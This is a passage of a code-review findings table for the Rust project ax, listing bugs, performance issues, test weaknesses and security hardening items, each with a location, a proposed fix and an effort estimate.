| M286 | `crates/ax-neural/src/dispatch.rs:486` | project_id is the raw root path string | Canonicalize once (std::fs::canonicalize, falling back to the given path) and normalize separators before using the path as a key, or reuse the project identifier the rest of ax already stores in the database. | S |
| M287 | `crates/ax-neural/src/embed_bakeoff.rs:12` | The same helpers and constants are copied across the harness files | Create one internal `fixture` module with LOCKED, is_locked, insertable docs, lexical_rank, cosine_rank, doc_text and median, and use it from every harness and test. | M |
| M288 | `crates/ax-neural/src/embed_bakeoff.rs:235` | Embedding failures are counted as measurements, and the latency numbers are not comparable | Propagate embedding errors (mark the candidate 'failed' with the reason), precompute document vectors for all candidates before timing, use rss::memory_report, and drop fields that are constants presented as measurements… | S |
| M289 | `crates/ax-neural/src/learning.rs:50` | Feedback secret screen skips executionId and has no size limits | Include execution_id in the screened text, widen the patterns (reuse the redaction helper used elsewhere in ax if one exists), and reject inputs over a fixed number of ids and bytes per field. | S |
| M290 | `crates/ax-neural/src/metrics.rs:20` | precision_at divides by the number of results returned, not by k | Divide by k (standard definition), or rename the metric to make the short-list behavior explicit, and use one helper everywhere including the tests. | S |
| M291 | `crates/ax-neural/src/metrics.rs:147` | Paraphrase recall keeps only the last paraphrase question | Collect paraphrase recalls in a Vec<f64> and report the mean, like the other metrics. | S |
| M292 | `crates/ax-neural/src/onnx_embed.rs:17` | Model directory falls back to the current directory when HOME is unset | Return an error when no home directory is known (use the same home resolver as the rest of ax), compare the checksum with a pinned value before creating the session, and hash with a streaming reader. | S |
| M293 | `crates/ax-neural/src/onnx_embed.rs:58` | A failed ONNX model load is cached for the life of the process | Cache only a successful load (OnceLock<Mutex<Option<OnnxMiniLm>>> and retry while None), and recover a poisoned lock with into_inner(). | S |
| M294 | `crates/ax-neural/src/query_prior.rs:13` | About 3,400 lines of experimental code ship in the production crate with no caller | Move the experiments behind a cargo feature or into a separate `ax-neural-lab` crate / examples directory, and factor the repeated pool and displacement code into helpers. Keep in ax-neural only what dispatch can reach. | M |
| M295 | `crates/ax-neural/src/share.rs:125` | checksum_matches compares hex case-sensitively | Compare with expected_hex.trim().eq_ignore_ascii_case(digest.as_str()), or parse the expected value with blake3::Hash::from_hex and compare hashes. | S |
| M296 | `crates/ax-neural/src/speed.rs:66` | Benchmark harness is compiled into the library and forces tempfile as a runtime dependency | Move the module behind #[cfg(test)] (or into benches/), and move tempfile to dev-dependencies. | S |
| M297 | `crates/ax-neural/src/speed.rs:97` | Speed comparison is not like-for-like and the test overwrites a tracked spec file | Compare equal work (both sides persisting, or neither), take the same number of samples for both, write results to target/ or a path given by an env var, and label the fronts that have no old equivalent. | M |
| M298 | `crates/ax-neural/src/store.rs:162` | Semantic search materializes a JSON hit for every stored vector before keeping ten | Keep a bounded min-heap of (score, rowid/ids) of size 10 and build JSON only for the survivors; run the embed + scan in spawn_blocking; add a LIMIT guard or an index on (model_id, dim). | S |
| M299 | `crates/ax-neural/src/store.rs:984` | Search tests pass without asserting anything when the runtime feature is off; several ax-pi paths have no test | Gate those tests with #[cfg(feature = "neural-runtime")] (so they show as not run) or inject a fake backend; add `, rowid ASC` to list_models; add round-trip tests for the ax-pi store and a two-run flush test. | M |
| M300 | `crates/ax-pi/src/economics.rs:196` | Graph-entity and indexed-path matching is plain substring/suffix, yet produces High confidence and auto-apply | Match entities on identifier boundaries (tokenize the pattern, require equality or a word-boundary match, skip very short names) and compare paths component-wise after normalizing; lower the confidence when the match is … | M |
| M301 | `crates/ax-pi/src/events.rs:32` | Event timestamp mixes milliseconds and nanoseconds, and token counts are truncated to u32 | Convert timeUnixNano to milliseconds (and accept the string form OTLP uses), use u32::try_from(...).unwrap_or(u32::MAX), and use saturating_add for cumulative counters. | S |
| M302 | `crates/ax-pi/src/integration.rs:116` | Integration state and context cache grow without bound in a long-lived process | Bound the cache (LRU or max entries + TTL), drop per-session state on SessionEnded after flushing, cap output_cache by bytes, remove pending_args on session end, and let economics_from borrow the state instead of cloning… | M |
| M303 | `crates/ax-pi/src/integration.rs:626` | Fallback tool call ids do not pair start with end, and pending arguments leak | Keep a per-session, per-tool FIFO of pending starts for events without an id, and clear pending entries on TurnEnded/SessionEnded. | S |
| M304 | `crates/ax-pi/src/integration.rs:657` | Full entity and path lists are cloned per tool event and joined per context request | Store entities/paths as Arc<[String]> (or a HashSet plus a precomputed version hash updated in set_graph_entities) and pass references into the advice function. | M |
| M305 | `crates/ax-pi/src/integration.rs:790` | Session rows are always written with created_at = 0 and updated_at = 0 | Track first-seen and last-event timestamps in AxSessionState and write those; keep created_at on conflict and use MAX(updated_at, excluded.updated_at). | S |
| M306 | `crates/ax-pi/src/report.rs:72` | Unfiltered economics report is labelled with one arbitrary session while summing all sessions | When no filter is given, report session_id as None ("all sessions") or pick the most recently updated session and filter the rows to it. | S |
| M307 | `crates/ax-pi/src/report.rs:76` | Report lists one model name per model call instead of distinct models | Collect into a BTreeSet (or dedupe preserving first-seen order) before building the report. | S |
| M308 | `crates/ax-pi/src/report.rs:113` | Optimization group shows the last row's reduction percent, and potential_cost is quadratic | Accumulate saved and current tokens per group and compute percent = saved / current at the end; index tools by id in a HashMap for potential_cost and remove the dead statement. | S |
| M309 | `crates/ax-pi/src/store.rs:149` | flush writes every row as its own autocommit statement | Wrap the whole flush in one transaction (pool.begin / commit) and track a high-water mark so stop() only writes rows added since the last flush. | S |
| M310 | `crates/ax-pi/src/store.rs:400` | agent_context_cache is written but never read or pruned | Either remove the table and the CacheRow plumbing, or load it and delete invalidated keys on flush so it reflects the live cache. | S |
| M311 | `crates/ax-pi/src/store.rs:441` | record_advice is not atomic and its optimization insert can hit a primary-key conflict | Use a UUID (or add the process id and a counter) for the call id, wrap the three statements in a transaction, and add ON CONFLICT DO NOTHING to the last insert. | S |
| M312 | `crates/ax-pi/src/store.rs:459` | Every store call opens a new pool, runs six DDL statements, and never closes the pool | Create the tables in the ax-db migration (or once per process behind a OnceCell), accept an existing &SqlitePool where the caller has one, open read-only for load, and close the pool explicitly. | M |
| M313 | `crates/ax-pi/tests/golden.rs:327` | Wall-clock assertion in a unit test can fail on a loaded machine | Move the timing check to a benchmark or mark it #[ignore]; assert on work done (for example no I/O, bounded allocations) instead of time; use tempfile::tempdir() in read_guard_ids.rs. | S |

### Index core (23)

| Id | Location | Finding | Fix | Effort |
|---|---|---|---|---|
| M314 | `crates/ax-core/src/lib.rs:232` | File-lock acquisition blocks a Tokio worker thread with std::thread::sleep | Make the wait async (`tokio::time::sleep` between `try_acquire_once` attempts) or run the acquisition inside `tokio::task::spawn_blocking`. | S |
| M315 | `crates/ax-core/src/lib.rs:992` | A new global.db connection pool is opened and closed for every policy match, guard and skill lookup | Cache the parsed rows keyed by global.db path + mtime/size (or a data_version pragma) in a process-wide OnceLock, and reuse one read-only pool. | S |
| M316 | `crates/ax-core/src/okf.rs:281` | OKF pages overwrite each other on name collisions, stale pages are never removed, and links break on `)` | Detect collisions and append a short id hash to the stem; write into a fresh temp directory and swap (or delete files not written in this run); percent-encode or wrap link targets in `<...>` and escape `]` in link text. | M |
| M317 | `crates/ax-core/tests/sync.rs:34` | ax-core integration tests read the developer's real ~/.ax/global.db | Give Ax an injectable global-db path (or set `AX_GLOBAL_DB` to a temp path in a shared test helper before the first Ax::init), and add a test that makes index_files fail and asserts the path stays pending. | S |
| M318 | `crates/ax-db/src/graph_history.rs:47` | Version allocation for graph history is a non-atomic read-modify-write | Take the whole batch (or at least each record) in one `BEGIN IMMEDIATE` transaction and allocate the version inside it; expose a batch API so record_versions_for_paths commits once. | S |
| M319 | `crates/ax-db/src/integrity.rs:1322` | Backup checksum reads the entire database file into memory | Hash with a streaming `blake3::Hasher` (`update_reader` / a 1 MiB read loop) and keep only the newest N backups. | S |
| M320 | `crates/ax-db/src/lib.rs:128` | checkpoint_truncate_nowait can return a pooled connection with busy_timeout = 0 | Use a dedicated connection for the checkpoint (`pool.acquire()` then `detach()` and close), or wrap the pragma change in a guard that closes the connection instead of returning it when the restore did not run. | S |
| M321 | `crates/ax-db/src/queries.rs:884` | Path filters are applied after the SQL LIMIT, so filtered searches miss existing matches | Push the path predicates into SQL (`AND n.file_path LIKE ? ESCAPE '\'` / NOT LIKE) before LIMIT, in all three branches. | S |
| M322 | `crates/ax-db/src/queries.rs:1257` | Doc extension statistics split on the first dot of the path instead of the last | Select `file_path` for doc nodes and derive the extension in Rust with `Path::extension()` (lower-cased), or use the SQL idiom `replace(file_path, rtrim(file_path, replace(file_path, '.', '')), '')`. | S |
| M323 | `crates/ax-db/src/queries.rs:1329` | clear_all runs five independent DELETEs without a transaction | Wrap the five statements in one transaction (`pool.begin()` ... `commit()`). | S |
| M324 | `crates/ax-db/src/replication.rs:159` | store_chunk scans the whole blob directory for every new chunk | Compute the directory size once per export/receive session and track it incrementally (pass a running total into store_chunk), or keep a small size ledger file updated under the same lock. | S |
| M325 | `crates/ax-db/src/replication.rs:772` | `counts` panics on a ledger table created before `history_rows` existed | Move the ledger table and its column into a numbered migration, and use `try_get(...).unwrap_or(0)` (or an explicit column list with COALESCE) in `counts`. | S |
| M326 | `crates/ax-db/tests/migration_v18.rs:37` | Migration tests do not test the migration and hard-code the schema version | In each rewind, drop the column or table (or build the old schema from a fixture) the way rewind_to_v16 does. Remove the `== 46` assertions or keep them in one dedicated test. | M |
| M327 | `crates/ax-extraction/src/languages/common.rs:16` | Persisted node ids come from std DefaultHasher | Use a fixed, specified hash such as blake3 (already a dependency) truncated to 16 hex characters, and keep it in one shared function in ax-types or ax-utils. Bump EXTRACTION_VERSION so existing databases reindex. | S |
| M328 | `crates/ax-extraction/src/orchestrator.rs:308` | The persist loop is duplicated between index_all and index_files | Move the shared work into `persist_results(&self, queries, results, content_hashes, on_progress)` and a `prepare_task(rel, content, opts)` helper, and call both from index_all and index_files. | M |
| M329 | `crates/ax-git/src/diff.rs:45` | base_ref and file_path go to git without option termination | Reject refs that start with '-' or fail `git check-ref-format --allow-onelevel`. Pass `--end-of-options` before refs and `--` before paths in every git call. | S |
| M330 | `crates/ax-resolution/src/frameworks/nestjs.rs:110` | Regexes compiled per call and quadratic prefix scans in extractors | Move every static pattern into `OnceLock<Regex>` (as rust.rs and laravel.rs already partly do). Compute controller prefixes in one forward pass, and use a precomputed newline-offset table with binary search for line numb… | S |
| M331 | `crates/ax-sync/src/git_hooks.rs:104` | Binary path is quoted only for whitespace, not for shell metacharacters | Always single-quote the path and escape embedded single quotes (`'` becomes `'\''`). Update `line_is_ax_invoke` to recognize the quoted form. | S |
| M332 | `crates/ax-sync/src/git_hooks.rs:325` | Removing hooks deletes user lines that only contain an ax marker substring | In `remove_git_sync_hooks`, remove only lines where `line_is_ax_invoke(trimmed, rest)` holds for a MANAGED_REST, the same rule repair uses. Keep the trailing newline and skip the write when nothing changed. | S |
| M333 | `crates/ax-sync/src/watcher.rs:204` | Gitignore is rebuilt from disk for every event path while the pending lock is held | Build the matcher once in `start` (`ignore::gitignore::Gitignore` or `ignore::WalkBuilder`-style matchers for nested files) and rebuild it only when a `.gitignore` event arrives. Run the filter before taking the lock. | M |
| M334 | `crates/ax-sync/src/watcher.rs:288` | Test mutates a process-wide env var that other tests in the binary read | Factor the parsing into `parse_debounce(Option<&str>)` and test that function without touching the environment, or run the test serially with `serial_test`. In the `.ax` test, also write a non-ignored file and wait for i… | S |
| M335 | `crates/ax-tia/src/reachability.rs:39` | One BFS per dirty node, then N+1 node lookups | Run one multi-source BFS (seed the frontier with all dirty ids, share a visited set), or at least share a visited set across runs. Keep the Node values from `sg.nodes` in a HashMap instead of querying again. | M |
| M336 | `crates/ax-utils/src/memory.rs:75` | macOS RSS probe spawns `ps` every 5 s from an async task | Use `libc::proc_pidinfo` / `task_info(MACH_TASK_BASIC_INFO)` on macOS (the `libc` crate is already a dependency), or call the probe inside `spawn_blocking`. Treat 0 as unknown rather than below the threshold. | S |

### Platform crates (global-db, share, installer, desktop, agent, telemetry, ship, plugins) (14)

| Id | Location | Finding | Fix | Effort |
|---|---|---|---|---|
| M337 | `crates/ax-agent/src/chat.rs:81` | chunk_text can panic or loop forever for small chunk sizes | Assert chunk_size > 0, and when walking back reaches start, walk forward to the next char boundary instead (or chunk by char_indices). | S |
| M338 | `crates/ax-agent/src/config.rs:309` | projects_for_switcher walks the home directory four levels deep on every call | Cache the scan result with a TTL (or refresh it in the background), and call it through spawn_blocking from async handlers. | S |
| M339 | `crates/ax-agent/src/cursor_auth.rs:151` | Missing vscdb auth keys become empty strings, which defeats the fallbacks and blanks live values on restore | Skip missing keys (do not insert ""), treat an empty token as missing in read_live_snapshot, and have write_vscdb_keys skip empty values. | S |
| M340 | `crates/ax-agent/src/cursor_auth.rs:159` | Switching Cursor profiles writes state.vscdb keys outside a transaction, with no busy timeout | Set conn.busy_timeout(...), wrap all key writes in one transaction (conn.transaction()), and write auth.json only after the commit succeeds. | S |
| M341 | `crates/ax-agent/src/profiles.rs:120` | Profile, Cursor-auth switching and desktop parsing have no tests for their risky paths | Add unit tests: create_profile rejects "" and "../x"; remove_profile never deletes outside profiles_base; write_vscdb_keys against a temp SQLite file; parse_trace_line with multibyte first tokens; consume_sse_blocking wi… | M |
| M342 | `crates/ax-desktop-client/src/lib.rs:43` | UI startup depends on a fixed 350 ms sleep and blocking bootstrap calls with no retry | Wait for readiness (a channel from EmbeddedServer, or poll /api/version with a deadline) and move bootstrap fetches into spawn_fetch, applied in update(). | S |
| M343 | `crates/ax-desktop-client/src/pages/logging.rs:289` | parse_trace_line slices the timestamp by byte index and panics on non-ASCII text | Use `time.get(11..19).map(str::to_string).unwrap_or(time)`, or parse the token with chrono and fall back to the raw token. | S |
| M344 | `crates/ax-desktop-client/src/pages/unresolved.rs:91` | The 'Enrich with LSP' button makes a blocking HTTP call on the UI thread and fetches LSP status twice | Drop the synchronous call. Give the background fetch a typed result (Receiver<Result<LspStatus,_>>) and store it in self.lsp when it arrives. | S |
| M345 | `crates/ax-desktop-client/src/server.rs:43` | A failure to start the embedded server is only printed, and the UI may silently talk to another process on the port | Bind the TcpListener synchronously in start() (or report readiness through a oneshot channel) and return Err when binding fails. After startup, check /api/version or /api/stats project_root against `root` before showing … | S |
| M346 | `crates/ax-global-db/src/graph.rs:105` | graph_slice inserts each sampled node into a temp table with its own statement | Insert with one `INSERT INTO slice_nodes SELECT ... FROM global_nodes WHERE project_id=? ORDER BY id LIMIT ?` per project inside a transaction, and stop once `limit` nodes are collected. | S |
| M347 | `crates/ax-global-db/src/policy.rs:404` | delete_policy_item_from uses a deferred transaction, which upsert_policy_item_from already documents as unsafe | Use `global.begin_with("BEGIN IMMEDIATE")` in delete_policy_item_from, as the upsert does. | S |
| M348 | `crates/ax-share/src/providers/github.rs:37` | Share sync has no timeouts: git can block on a credential prompt and HTTP clients wait forever | Set GIT_TERMINAL_PROMPT=0 and GCM_INTERACTIVE=never, use Stdio::null() for stdin, and wrap the git calls in a timeout (spawn plus wait_timeout or tokio::process with tokio::time::timeout). Build one shared reqwest Client… | M |
| M349 | `crates/ax-share/src/sync.rs:39` | All projects share one global work/push directory, so concurrent syncs delete each other's files | Use a per-run temporary directory (tempfile::TempDir under the cache root, or one keyed by project hash plus pid) and drop it when the run ends. Optionally also take a per-project lock file. | S |
| M350 | `crates/ratatouille/src/bump.rs:274` | Any mention of 'breaking change' in a commit body forces a major release | Match only lines that start with `BREAKING CHANGE:` or `BREAKING-CHANGE:` (case-sensitive, per the spec) in the body/footer, and keep the `!` check for subjects. Add a test for the negated phrase. | S |

### Installers, scripts, CI, site (55)

| Id | Location | Finding | Fix | Effort |
|---|---|---|---|---|
| M351 | `.github/workflows/chocolatey.yml:43` | Workflow input is expanded straight into a PowerShell script (expression injection) | Pass the input through `env: TAG: ${{ inputs.tag }}` and read `$env:TAG`. Anchor the regex as `^v?\d+\.\d+\.\d+$`. | S |
| M352 | `Dockerfile.standalone:14` | `COPY . .` sends the local target-dev build tree into the image build context | Add target-dev, **/target-dev, target-ui and dist to .dockerignore. Pin the base images by digest, or at least by minor version. | S |
| M353 | `install-slim.sh:193` | Slim installer replaces the working binary before checking the new one runs | Run `"$TARGET_BIN.new" version` before the `mv`, and remove the .new file and stop on failure, exactly as install-admin.sh does. | S |
| M354 | `install.sh:129` | One non-numeric release tag breaks version resolution in install.sh and install.ps1 | Parse only the leading `\d+(\.\d+){0,2}` and skip or rank lower the tags that do not match, as install-admin.ps1 line 119 does (`-replace '[^0-9.].*$'`). Catch the parse error per tag instead of for the whole list. | S |
| M355 | `scripts/bench-agent-efficiency/__pycache__/gauntlet.cpython-314.pyc:1` | Compiled Python bytecode is committed although .gitignore excludes __pycache__/ | `git rm --cached -r scripts/bench-agent-efficiency/__pycache__` and commit. Optionally set PYTHONDONTWRITEBYTECODE=1 in run-savings-gauntlet.sh, as context-cache-gauntlet.sh does. | S |
| M356 | `scripts/bench-agent-efficiency/gauntlet.py:396` | Live benchmark arm runs Claude Code with all permissions skipped in the real repository | Run the live arm in a temporary copy (git worktree or `git archive HEAD \| tar -x`), as reuse_live.py does for its projects. Pass `--disallowedTools Bash,Edit,Write,NotebookEdit`, or a permission mode that only allows rea… | S |
| M357 | `scripts/bench-agent-efficiency/mcp_client.py:58` | MCP client timeout leaves a reader thread on stdout; a failed handshake leaks the server process | Use one long-lived reader thread that feeds a queue.Queue, and call queue.get(timeout=...). Wrap the initialize call in try/except that kills self.proc before re-raising. | S |
| M358 | `scripts/bootstrap-ops.ps1:17` | Obsolete bootstrap script stages everything, commits with a stale message and can create a public repo | Delete bootstrap-ops.ps1, import-chat-specs.py and create-global-db.sh, or move them to an archive folder with a README. Otherwise replace `git add -A` with an explicit path list, remove `-Force` tagging, and refuse to r… | S |
| M359 | `scripts/calm-lists-mutants.sh:80` | Mutant M18 is listed twice and counted twice | Delete line 80, or give it a different mutation if a second M18 variant was intended. | S |
| M360 | `scripts/context-safety/changed_coverage.py:48` | Diff parser counts the `+++ /dev/null` header of a deleted file as an added line | Handle `+++ ` lines first: set `file = line[6:] if line.startswith('+++ b/') else None` and `continue`. Skip `--- ` lines the same way. Use python3 in run.sh. | S |
| M361 | `scripts/ensure-cloudflare-tunnel.ps1:103` | Tunnel script installs an unverified amd64 cloudflared on ARM as administrator | Choose cloudflared-windows-arm64.exe when the architecture is Arm64. Verify the download with Get-AuthenticodeSignature (signer Cloudflare) or a published SHA256. Download install.ps1 to a file and verify it rather than … | S |
| M362 | `scripts/gauntlet-git-hooks.sh:102` | Gauntlets pass the binary to check-cli-docs.mjs through AX_BIN, which the script never reads | Pass the path as the first argument, as gauntlet-install-daemon-hygiene.sh line 128 does, or make check-cli-docs.mjs honour process.env.AX_BIN. | S |
| M363 | `scripts/gauntlet-per-turn-memory.sh:55` | Four gauntlet scripts copy-paste the same 120-line harness and hard-coded baseline lists | Move the shared layers into scripts/lib/gauntlet.sh (changed_lines, run_workspace_against_baseline, clippy_changed_lines, rustfmt_drift, build_and_check_docs) and keep one baseline file per spec. Each gauntlet then only … | M |
| M364 | `scripts/mutants-per-turn-memory.sh:59` | Most manual mutant runners leave a mutated source file behind on Ctrl+C or a crash | Put one `mutate_and_test` helper in scripts/lib/ that records the file, traps EXIT INT TERM to restore it from git or the backup, and takes a lock directory like dav-mutants.sh. Then make every runner use it. | M |
| M365 | `scripts/mutate-spec-registry.sh:6` | The mutant restore strips the final newline and leaves spec_registry.rs modified after every run | Back up with `cp "$file" "$backup"` and restore with `cp`, as the other runners do, or use `git checkout -- "$file"`. In the Python step, exit nonzero when `text.count(source) != 1`. | S |
| M366 | `scripts/neural-agent-live.py:312` | Live Neural eval exits 0 when every arm failed and leaves daemons running on error | Return nonzero when `not successes`. Stop daemons in a finally that loops over every project created. Default --out to target-dev/ and copy the file into docs only on purpose. | S |
| M367 | `scripts/neural-agent-suite.py:212` | Missing binary overwrites the existing results file, even with --merge | Print the not_measured report to stdout and exit 2 without writing, or write it only when the output file does not exist yet. | S |
| M368 | `scripts/neural-coverage.py:23` | Neural coverage floors are all 0.0, so the floor gate can never fail | Set each floor to the measured coverage, minus the uncovered lines documented in EVIDENCE.md. Add a negative control in the gauntlet that zeroes only one Neural file's DA lines and expects the floor check to fail. | S |
| M369 | `scripts/neural-realworld-agent.py:41` | Real-world agent runner edits the live checkout and never restores ax.json | Run each attempt in a throwaway `git worktree add` (or a copy) and delete it afterwards. At minimum, snapshot ax.json and run `git stash`/`git diff --quiet` checks before each attempt, restore in `finally`, and fail hard… | M |
| M370 | `scripts/neural-realworld-agent.py:112` | Agent timeout result contains unreachable `if False` code | Decode `exc.stderr` (bytes or str) and keep the last 1000 chars. Delete the `if False` branch. | S |
| M371 | `scripts/neural-realworld-daemon.py:65` | Daemon and watchdog restart a failing agent matrix forever | Cap restarts (for example 5 per hour) with exponential backoff, and stop on exit codes that mean a configuration error. Use a per-user directory (target-dev/ or mkdtemp) for logs and pid files. Keep one of the two launch… | S |
| M372 | `scripts/picker-ide-mutants.sh:16` | Shell mutant runners leave source mutated when interrupted | Track the current file in a variable, and add `trap 'restore' EXIT INT TERM HUP` that moves the .orig back and verifies it with cmp/sha, as neural-mutants.sh and spec-recheck-mutants.sh already do. | S |
| M373 | `scripts/picker-ide-mutants.sh:28` | Shell mutant runners count a build failure as a killed mutant | Capture the suite output and count a kill only when it shows `test result: FAILED` (cargo) or `ℹ fail [1-9]` (node). Treat `error[E`/`could not compile`/SyntaxError as a run failure. Better: move these to one shared runn… | M |
| M374 | `scripts/policy-dedup-mutants.py:119` | Four Python mutant runners and five shell runners duplicate the same engine | Extract one `scripts/mutants_lib.py` (apply exactly once, restore and hash-check in finally/trap, classify killed/survived/build-error), and turn each spec's runner into a MUTANTS table that calls it. | M |
| M375 | `scripts/release-tag.ps1:41` | Release wait loop can match an earlier workflow run because of mixed time zones | Compare in UTC on both sides: `([datetime]::Parse($_.createdAt, $null, 'AdjustToUniversal,AssumeUniversal')) -ge $requestedAt`. Better: capture the new run id from `gh run list` immediately after dispatch, or use `gh wor… | S |
| M376 | `scripts/rewrite-commit-dates.sh:5` | Script rewrites every branch's history with fabricated dates, with no guard | Delete the script if it was a one-off. If it must stay, require an explicit `--yes` and a ref argument, refuse to run on a dirty tree or on main, and document why it exists. | S |
| M377 | `scripts/ship-local.ps1:112` | ship-local prints a release command that release-tag.ps1 always refuses | Print `.\scripts\release-tag.ps1 -Wait`. Remove the -Force forwarding in publish-release.ps1, and remove or redirect -Bump to scripts/set-version.py with a PR note. | S |
| M378 | `scripts/test_install_self_heal.py:60` | Self-heal 'fixture cleanup' test exercises its own copy of the logic, not the installer | Run install.sh with a temp HOME and a fixture tree (as test-install-admin.sh does), and assert the files are gone. For the ps1 ordering, search for the invocation line with a `^\s*Clear-AxInstallState` regex after the de… | M |
| M379 | `site/netlify/functions/admin-telemetry.ts:280` | Non-numeric `days` becomes NaN and is interpolated into every HogQL query | Use `Number.isFinite(n) ? clamp(n) : 30`. Check `type` against the allowed set before calling buildDashboard. Do the auth check before the missing-env 503, or drop `missing_env` from the public response. | S |
| M380 | `site/scripts/audit-documentation.mjs:78` | Documentation audit crashes on a manifest entry without `data` | Use `!(entry.state \|\| String(entry.data ?? '').startsWith('public'))`. | S |
| M381 | `site/scripts/capture-site-design.mjs:156` | Site-design capture overwrites manifest-tracked screenshots without updating the manifest | Have capture-site-design.mjs either write to its own site-design/ folder only, or append manifest entries with the same shape as capture-homepage.mjs (or call a shared helper). | S |
| M382 | `site/src/components/CinematicHome.astro:1` | Retired cinematic homepage components are dead code | Delete the unused components, together with scripts/live-terminal.js if it is only used here, or move them to an archive branch. | S |
| M383 | `site/src/lib/install-command.ts:54` | Install picker replaces base-aware links with root-relative ones | Read the base from a data attribute (for example `data-base={base}` on the picker) and prefix it in select(). Use `base` in MinimalDownload's static links. | S |
| M384 | `site/src/pages/admin/dashboard.astro:16` | Admin dashboard loads Chart.js from a CDN without Subresource Integrity | Bundle chart.js through the Astro build (it is already referenced as a type import), or add `integrity="sha384-..." crossorigin="anonymous"`. Add a Content-Security-Policy header for /admin/* in netlify.toml (script-src … | S |
| M385 | `site/src/pages/admin/dashboard.astro:338` | Overlapping dashboard loads race and can leave charts or numbers from the wrong range | Keep the current AbortController in module scope and abort it at the start of load(). Ignore responses whose request id is not the latest. | S |
| M386 | `site/src/pages/admin/login.astro:73` | Admin bearer token stored in sessionStorage on the public docs origin | Have admin-auth set an HttpOnly, Secure, SameSite=Strict cookie scoped to /v1/admin, and check it plus an Origin header server-side. Remove autocomplete="off" from the form. | M |
| M387 | `site/tests/azure-deploy.test.ts:21` | Tests leave temp directories behind | Return the directory and remove it in a try/finally, or use node:test's `t.after(() => rmSync(dir, { recursive: true, force: true }))`. | S |
| M388 | `site/tests/home-minimal.test.ts:36` | Tests assert exact minified CSS strings (change detectors) | Keep a few behavior-level checks (reduced-motion handling, no external fonts) and move visual fidelity to a screenshot or computed-style check in a browser test. Parse CSS with a parser instead of regexes on minified tex… | M |
| M389 | `site/tests/install-script.test.ts:282` | Installer run without a timeout can hang the suite | Use runInstaller(installers[1], f.env), or pass `timeout: 30_000` and assert on result.error. | S |
| M390 | `slim/Dockerfile.dockerignore:3` | slim/dist build output is not excluded from the build context | Add `slim/dist` to slim/Dockerfile.dockerignore. | S |
| M391 | `slim/README.md:290` | README says the Koyeb link sets a command; tests require that it does not | Change the bullet to 'a deploy URL with the -server image and variables (no command override)', and move the 'Build the image locally' line out of the platform list. | S |
| M392 | `slim/ax-serve-repo.sh:57` | Restart with an existing checkout never fetches and ignores a changed AX_REPO_REF | When the checkout exists, run `git fetch --depth 1 origin "${AX_REPO_REF:-HEAD}" && git checkout --force FETCH_HEAD`, or at least warn when the checked-out ref differs from AX_REPO_REF. | S |
| M393 | `slim/ax-serve-repo.sh:59` | Repository token from AX_REPO_URL persists in .git/config inside the served project root | Clone with the credential out of band, for example `git -c http.extraHeader="Authorization: Bearer $AX_REPO_TOKEN" clone <url-without-token>`. Or, right after cloning, run `git remote set-url origin "$(printf %s "$AX_REP… | S |
| M394 | `slim/azure/create-job.sh:43` | --help prints script code because the sed range is too wide | Use `sed -n '2,20p'`. Better, print only comment lines: `sed -n '2,/^[^#]/{/^#/s/^# \{0,1\}//p}' "$0"`. | S |
| M395 | `slim/azure/create-job.sh:66` | Repository URL with its token is passed on the az command line | Read the URL from stdin or a file, or reference Key Vault (`ax-repo-url=keyvaultref:<uri>,identityref:<id>`). At minimum, document that the token should be a short-lived, read-only fine-grained token. | M |
| M396 | `telemetry-worker/src/index.ts:141` | Event names that match Object.prototype keys crash the request with a 500 | Use `const spec = Object.hasOwn(EVENTS, e.event) ? EVENTS[e.event] : undefined;` (or build EVENTS with Object.create(null) or a Map), and add a test for prototype-named events. | S |
| M397 | `tools/ax-admin-e2e.sh:37` | E2E script depends on uuidgen and shasum, which minimal Linux images lack | Generate keys with `od -An -tx1 -N16 /dev/urandom \| tr -d ' \n'` (or openssl rand -hex 16), and hash with `sha256sum` when available, falling back to `shasum -a 256`. | S |
| M398 | `tools/ax_admin_mutants.py:180` | A mutant that times out aborts the whole mutation run | Catch subprocess.TimeoutExpired in run_mutant and return 'killed by timeout' (or 'BROKEN (timeout)'), then continue with the next mutant. | S |
| M399 | `tools/gauntlet-ax-admin.sh:78` | Known failing tests are frozen into a hard-coded baseline | Fix or #[ignore] the two tests with a tracked issue, or have the gauntlet fail when a baseline test unexpectedly passes so the list is kept current. | S |
| M400 | `tools/gauntlet-ax-admin.sh:134` | File list for the UTF-8/BOM check is word-split | Iterate with `git diff -z --name-only main...HEAD \| while IFS= read -r -d '' f; do ...; done` (and likewise with `ls-files -z`). | S |
| M401 | `tools/gauntlet-content-width.sh:27` | 'Negative controls' grep for a nonexistent marker and prove nothing | Make each control run the real check against a deliberately broken copy, for example copy index.css to a temp file with the target line removed and assert that the same grep fails on it. Otherwise, delete the misleading … | S |
| M402 | `tools/gauntlet-md-editor-caret.ps1:26` | `return` inside ForEach-Object does not stop the polling loop | Use a `for ($i = 0; $i -lt 20 -and -not $ok; $i++) { ... }` loop or `foreach ($i in 1..20) { ...; if ($ok) { break } }`. | S |
| M403 | `tools/gauntlet-md-editor-caret.sh:17` | Gauntlet tests whatever server already answers on port 7070 | Start the target-dev binary on a free port (`--port 0` and parse the URL, as ax-admin-e2e.sh does), and kill it in an EXIT trap. | S |
| M404 | `tools/gauntlet-policy-revisions.sh:52` | Shell mutant runners count a compile error as a killed mutant | Capture the output and require `test result: FAILED` with no `error[E`/`could not compile`, as ax_admin_mutants.py does. Better, consolidate the shell mutants into that runner. | S |
| M405 | `tools/gauntlet-verbose-mcp-settings.sh:10` | GAUNTLET_NEGATIVE switch is dead code | Implement the control: inject `aria-label="Verbose MCP logging"` into a temp copy of Logging.tsx and assert that the S2 check fails on it. Otherwise, remove the flag and its comment. | S |

### Cross-cutting security (2)

| Id | Location | Finding | Fix | Effort |
|---|---|---|---|---|
| M406 | `crates/ax-web/src/agent_pty.rs:186` | PTY input write blocks a Tokio worker; output is lossy UTF-8 split at 8 KiB chunk boundaries | Move writes to spawn_blocking or a dedicated writer thread fed by a bounded channel. Keep a carry-over buffer for incomplete UTF-8 sequences (or send binary frames), and use a bounded output channel. | S |
| M407 | `crates/ax-web/src/share_auth.rs:24` | axn_ node tokens are routed into client-token auth and always rejected; share token compared non-constant-time | Either authenticate axn_ with authenticate_node_token_for_project and an explicit scope map, or drop axn_ from the filter so the error is clear. Use subtle::ConstantTimeEq for the share-token comparison. | S |

